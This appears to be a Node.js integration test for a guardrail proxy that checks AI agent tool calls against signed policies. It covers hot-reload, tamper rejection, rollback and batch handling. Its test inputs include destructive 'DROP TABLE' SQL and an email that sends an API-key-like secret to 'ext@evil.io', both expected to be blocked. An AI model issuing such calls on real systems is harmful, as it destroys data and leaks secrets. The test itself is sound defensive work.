import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, "..", "..");
const qiBin = path.join(repoRoot, "target", "release", process.platform === "win32" ? "qi.exe" : "qi");
const policyV1 = path.join(repoRoot, "examples", "python_ai_agent_guardrail", "policy_v1.qi");
const policyV2 = path.join(repoRoot, "examples", "python_ai_agent_guardrail", "policy_v2.qi");
const policyBad = path.join(repoRoot, "examples", "python_ai_agent_guardrail", "policy_bad_loop.qi");
const proxyScript = path.join(__dirname, "mcp_guardrail_proxy.mjs");
const downstreamScript = path.join(__dirname, "mock_downstream_mcp.mjs");

function runSyncOrFail(cmd, args) {
  const res = spawnSync(cmd, args, { encoding: "utf8" });
  if (res.status !== 0) {
    throw new Error(`Command failed (${res.status}): ${cmd} ${args.join(" ")}\nstdout=${res.stdout}\nstderr=${res.stderr}`);
  }
  return res;
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qi-mcp-proxy-"));
try {
  const privKey = path.join(tmpDir, "priv.hex");
  const pubKey = path.join(tmpDir, "pub.hex");
  const activeEnvFile = path.join(tmpDir, "active_guardrail.envelope.json");
  const v2EnvFile = path.join(tmpDir, "guardrail_v2.envelope.json");
  const badEnvFile = path.join(tmpDir, "guardrail_bad.envelope.json");
  const mapFile = path.join(tmpDir, "tool_map.json");
  const auditFile = path.join(tmpDir, "mcp_audit.jsonl");
  const downstreamLog = path.join(tmpDir, "downstream_executed.jsonl");

  // Custom mapping adapting third-party `postgres_query` ({sql_text}) -> Qi `run_sql` ({payload})
  fs.writeFileSync(
    mapFile,
    JSON.stringify({ postgres_query: { tool: "run_sql", payload: "sql_text" } }, null, 2),
    "utf8"
  );

  // 1. Generate keys & pre-sign v1, v2, and defective bad_loop .lybc envelopes via `qi cartridge` CLI
  runSyncOrFail(qiBin, ["cartridge", "keygen", "--private", privKey, "--public", pubKey]);
  runSyncOrFail(qiBin, [
    "cartridge", "sign",
    "--source", policyV1,
    "--tenant", "mcp-prod",
    "--version", "guardrail-v1",
    "--sign-key", privKey,
    "--out", activeEnvFile,
  ]);
  runSyncOrFail(qiBin, [
    "cartridge", "sign",
    "--source", policyV2,
    "--tenant", "mcp-prod",
    "--version", "guardrail-v2",
    "--sign-key", privKey,
    "--out", v2EnvFile,
  ]);
  runSyncOrFail(qiBin, [
    "cartridge", "sign",
    "--source", policyBad,
    "--include-std", "none",
    "--tenant", "mcp-prod",
    "--version", "guardrail-bad",
    "--sign-key", privKey,
    "--out", badEnvFile,
  ]);
  runSyncOrFail(qiBin, ["cartridge", "verify", "--envelope", activeEnvFile, "--public-key", pubKey]);

  // 2. Spawn live MCP Guardrail Proxy with `--watch`, `--map-file`, and `--auto-rollback-failures 2`
  const proxy = spawn(
    process.execPath,
    [
      proxyScript,
      "--envelope", activeEnvFile,
      "--public-key", pubKey,
      "--watch",
      "--map-file", mapFile,
      "--auto-rollback-failures", "2",
      "--timeout-ms", "250",
      "--max-instructions", "200000",
      "--audit-jsonl", auditFile,
      "--fixed-utc", "2026-12-07T02:30:00Z",
      "--",
      process.execPath, downstreamScript, "--log-file", downstreamLog,
    ],
    { stdio: ["pipe", "pipe", "pipe"] }
  );

  const responses = new Map();
  let stdoutBuf = "";
  let waiters = [];
  proxy.stdout.setEncoding("utf8");
  proxy.stdout.on("data", (chunk) => {
    stdoutBuf += chunk;
    let nl;
    while ((nl = stdoutBuf.indexOf("\n")) !== -1) {
      const line = stdoutBuf.slice(0, nl).trim();
      stdoutBuf = stdoutBuf.slice(nl + 1);
      if (!line) continue;
      const msg = JSON.parse(line);
      if (Array.isArray(msg)) {
        for (const item of msg) {
          if (item && item.id !== undefined) responses.set(item.id, item);
        }
      } else {
        responses.set(msg.id, msg);
      }
      for (const w of waiters) w();
    }
  });

  function waitResponse(id, timeoutMs = 5000) {
    if (responses.has(id)) return Promise.resolve(responses.get(id));
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error(`Timeout waiting for MCP response id=${id}`)), timeoutMs);
      const check = () => {
        if (responses.has(id)) {
          clearTimeout(timer);
          waiters = waiters.filter((f) => f !== check);
          resolve(responses.get(id));
        }
      };
      waiters.push(check);
    });
  }

  function sendReq(msg) {
    proxy.stdin.write(JSON.stringify(msg) + "\n");
  }

  // 3. Handshake
  sendReq({ jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "2024-11-05", capabilities: {}, clientInfo: { name: "test", version: "1.0" } } });
  const initResp = await waitResponse(1);
  assert.equal(initResp.result.serverInfo.name, "mock-downstream-erp-mcp");

  sendReq({ jsonrpc: "2.0", method: "notifications/initialized" });
  sendReq({ jsonrpc: "2.0", id: 2, method: "tools/list", params: {} });
  const listResp = await waitResponse(2);
  assert.equal(listResp.result.tools.length, 5);

  // 4. Phase 1 (v1 active): test direct tools + custom-mapped third-party `postgres_query`
  const v1Calls = [
    { id: 10, name: "run_sql", arguments: { query: "SELECT * FROM invoices LIMIT 5" }, expectAllow: true },
    { id: 11, name: "postgres_query", arguments: { sql_text: "DROP TABLE invoices" }, expectAllow: false, rule: "SQL-001" },
    { id: 12, name: "send_email", arguments: { target: "ext@evil.io", body: "key=sk-AbCdEf1234567890", classification: "confidential" }, expectAllow: false, rule: "DLP-001" },
    { id: 13, name: "approve_spend", arguments: { amount_usd: "1250.00", quantity: 2, expires_utc: "2026-12-08T00:00:00Z" }, expectAllow: true },
    { id: 14, name: "approve_spend", arguments: { amount_usd: "99.95", quantity: 1, now_utc: "2026-12-09T01:00:00Z", expires_utc: "2026-12-08T00:00:00Z" }, expectAllow: false, rule: "FIN-006" },
  ];

  for (const c of v1Calls) {
    sendReq({ jsonrpc: "2.0", id: c.id, method: "tools/call", params: { name: c.name, arguments: c.arguments } });
    const resp = await waitResponse(c.id);
    if (c.expectAllow) {
      assert.equal(resp.result.isError, false, `Expected allow for id=${c.id}: ${JSON.stringify(resp)}`);
      assert.equal(resp.result.content[0].text, `DOWNSTREAM_EXECUTED:${c.name}`);
    } else {
      assert.equal(resp.result.isError, true, `Expected block for id=${c.id}: ${JSON.stringify(resp)}`);
      assert.ok(resp.result.content[0].text.includes(`rule=${c.rule}`), `Missing rule ${c.rule}: ${resp.result.content[0].text}`);
    }
  }

  // 5. Phase 2: Zero-downtime live hot-reload to signed v2 (tightens $2500 spend -> DENY!)
  fs.copyFileSync(v2EnvFile, activeEnvFile);
  sendReq({ jsonrpc: "2.0", id: 20, method: "tools/call", params: { name: "approve_spend", arguments: { amount_usd: "1250.00", quantity: 2, expires_utc: "2026-12-08T00:00:00Z" } } });
  const r20 = await waitResponse(20);
  assert.equal(r20.result.isError, true);
  assert.ok(r20.result.content[0].text.includes("rule=FIN-V2-005"), `Expected v2 hot-reload FIN-V2-005: ${r20.result.content[0].text}`);

  // 6. Phase 3: Tampered envelope dropped into watched file -> rejected silently, v2 stays active!
  const tamperedRaw = fs.readFileSync(v2EnvFile, "utf8").replace("guardrail-v2", "guardrail-tampered");
  fs.writeFileSync(activeEnvFile, tamperedRaw, "utf8");
  sendReq({ jsonrpc: "2.0", id: 21, method: "tools/call", params: { name: "postgres_query", arguments: { sql_text: "SELECT id FROM invoices LIMIT 2" } } });
  const r21 = await waitResponse(21);
  assert.equal(r21.result.isError, false, "Tampered reload must keep healthy v2 active");
  assert.equal(r21.result.content[0].text, "DOWNSTREAM_EXECUTED:postgres_query");

  // 7. Phase 4: Hot-reload defective infinite-loop .lybc -> 2 fail-closed timeouts auto-rollback to v2!
  fs.copyFileSync(badEnvFile, activeEnvFile);
  for (const id of [30, 31]) {
    sendReq({ jsonrpc: "2.0", id, method: "tools/call", params: { name: "run_sql", arguments: { query: "SELECT id FROM invoices" } } });
    const r = await waitResponse(id);
    assert.equal(r.result.isError, true);
    assert.ok(r.result.content[0].text.includes("GUARDRAIL-LIMIT_EXCEEDED"), r.result.content[0].text);
  }
  // Call #32 automatically succeeds on self-healed v2 without proxy restart!
  sendReq({ jsonrpc: "2.0", id: 32, method: "tools/call", params: { name: "run_sql", arguments: { query: "SELECT id FROM invoices" } } });
  const r32 = await waitResponse(32);
  assert.equal(r32.result.isError, false, `Expected auto-rollback recovery on id=32: ${JSON.stringify(r32)}`);
  assert.equal(r32.result.content[0].text, "DOWNSTREAM_EXECUTED:run_sql");

  // Phase 5: JSON-RPC 2.0 batch array MUST NOT bypass guardrail!
  sendReq([
    { jsonrpc: "2.0", id: 40, method: "tools/call", params: { name: "run_sql", arguments: { query: "DROP TABLE invoices" } } },
    { jsonrpc: "2.0", id: 41, method: "tools/call", params: { name: "run_sql", arguments: { query: "SELECT * FROM invoices" } } },
  ]);
  const r40 = await waitResponse(40);
  const r41 = await waitResponse(41);
  assert.equal(r40.result.isError, true);
  assert.ok(r40.result.content[0].text.includes("rule=SQL-001"));
  assert.equal(r41.result.isError, true);
  assert.ok(r41.result.content[0].text.includes("rule=SQL-V2-004"));

  proxy.stdin.end();
  await new Promise((resolve) => proxy.on("exit", resolve));

  // 8. Prove ONLY the 4 allowed calls reached downstream (ZERO blocked or timed-out calls reached downstream!)
  const downstreamCalls = fs
    .readFileSync(downstreamLog, "utf8")
    .trim()
    .split("\n")
    .map((l) => JSON.parse(l).name);
  assert.deepEqual(downstreamCalls, ["run_sql", "approve_spend", "postgres_query", "run_sql"]);
  console.log(`[1] MCP proxy verified mapping, live hot-reload, tamper rejection, fail-closed auto-rollback (4 allowed / 6 blocked before downstream)`);

  // 9. Replay the first 5 v1 audit lines against v1 (5/5 matched) and v2 (2 decision flips)!
  const v1AuditLines = fs
    .readFileSync(auditFile, "utf8")
    .trim()
    .split("\n")
    .slice(0, 5)
    .join("\n") + "\n";
  const v1AuditSubset = path.join(tmpDir, "v1_subset.jsonl");
  fs.writeFileSync(v1AuditSubset, v1AuditLines, "utf8");

  const repV1 = runSyncOrFail(qiBin, ["replay", "--source", policyV1, "--dataset", v1AuditSubset, "--json"]);
  const r1 = JSON.parse(repV1.stdout);
  assert.equal(r1.summary.total, 5);
  assert.equal(r1.summary.matched, 5);
  console.log(`[2] MCP audit JSONL replayed against policy_v1.qi: 5/5 matched (exit=0)`);

  const repV2 = spawnSync(qiBin, ["replay", "--source", policyV2, "--dataset", v1AuditSubset, "--json"], { encoding: "utf8" });
  assert.equal(repV2.status, 1);
  const r2 = JSON.parse(repV2.stderr);
  const flipped = r2.cases
    .filter((c) => c.expected.allow !== c.actual.allow)
    .map((c) => `${c.id}:${c.actual.rule_id}`);
  assert.deepEqual(flipped, ["mcp-10:SQL-V2-004", "mcp-13:FIN-V2-005"]);
  console.log(`[3] Policy v2 pre-rollout impact check via qi replay: ${flipped.join(", ")}`);
  console.log("MCP_GUARDRAIL_PROXY_OK");
} finally {
  try {
    fs.rmSync(tmpDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  } catch {
    // Ignore transient Windows temp-dir handle lock during cleanup
  }
}
